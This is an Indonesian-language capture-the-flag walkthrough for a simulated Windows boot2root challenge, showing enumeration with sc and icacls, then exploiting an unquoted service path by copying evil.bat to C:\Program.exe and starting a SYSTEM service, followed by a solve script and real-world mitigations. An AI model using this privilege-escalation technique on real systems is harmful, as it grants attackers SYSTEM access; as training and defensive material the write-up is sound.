# Walkthrough — Boot2Root Windows (Simulasi Unquoted Service Path)

1. Jalankan:

   ```bash
   python3 boot2root_sim.py
   ```

2. Enumerasi di prompt `C:\Users\player>`:

   ```
   whoami
   dir
   sc query
   sc qc BackupSvc
   icacls C:\
   ```

   `sc qc BackupSvc` menampilkan:

   ```
   BINARY_PATH_NAME   : C:\Program Files\Backup Tool\backup.exe
   SERVICE_START_NAME : LocalSystem
   ```

   Tidak ada tanda kutip di path yang mengandung spasi. Windows akan mencoba:
   `C:\Program.exe`, `C:\Program Files\Backup.exe`, `C:\Program Files\Backup Tool\backup.exe`, ...
   `icacls C:\` menunjukkan `BUILTIN\Users:(CI)(WD,AD,WEA,WA)` sehingga user dapat menulis di root `C:\`.

3. Siapkan payload (sudah tersedia `C:\Users\player\evil.bat` yang berisi perintah copy flag):

   ```
   type C:\Users\player\evil.bat
   copy C:\Users\player\evil.bat C:\Program.exe
   sc start BackupSvc
   type C:\Temp\flag.txt
   ```

   Saat `BackupSvc` dijalankan sebagai SYSTEM, payload di `C:\Program.exe` dieksekusi dan
   menyalin flag ke `C:\Temp\flag.txt`. `type` menampilkan `LKS{...}`.

4. Submit flag. Versi skrip:

   ```bash
   cat > /tmp/solve.txt <<'EOF'
   sc qc BackupSvc
   copy C:\Users\player\evil.bat C:\Program.exe
   sc start BackupSvc
   type C:\Temp\flag.txt
   EOF
   python3 boot2root_sim.py --script /tmp/solve.txt
   ```

# Mitigasi (di dunia nyata)

- Perbaiki path layanan agar dibungkus tanda kutip, misalnya `binPath= "\"C:\Program Files\Backup Tool\backup.exe\""` pada perintah sc config.
- Pastikan `C:\` dan folder program hanya dapat ditulis Administrator/SYSTEM (hapus hak
  `Users` untuk create/write).
- Audit semua layanan dengan path berspasi tanpa kutip dan periksa ACL direktori induk.
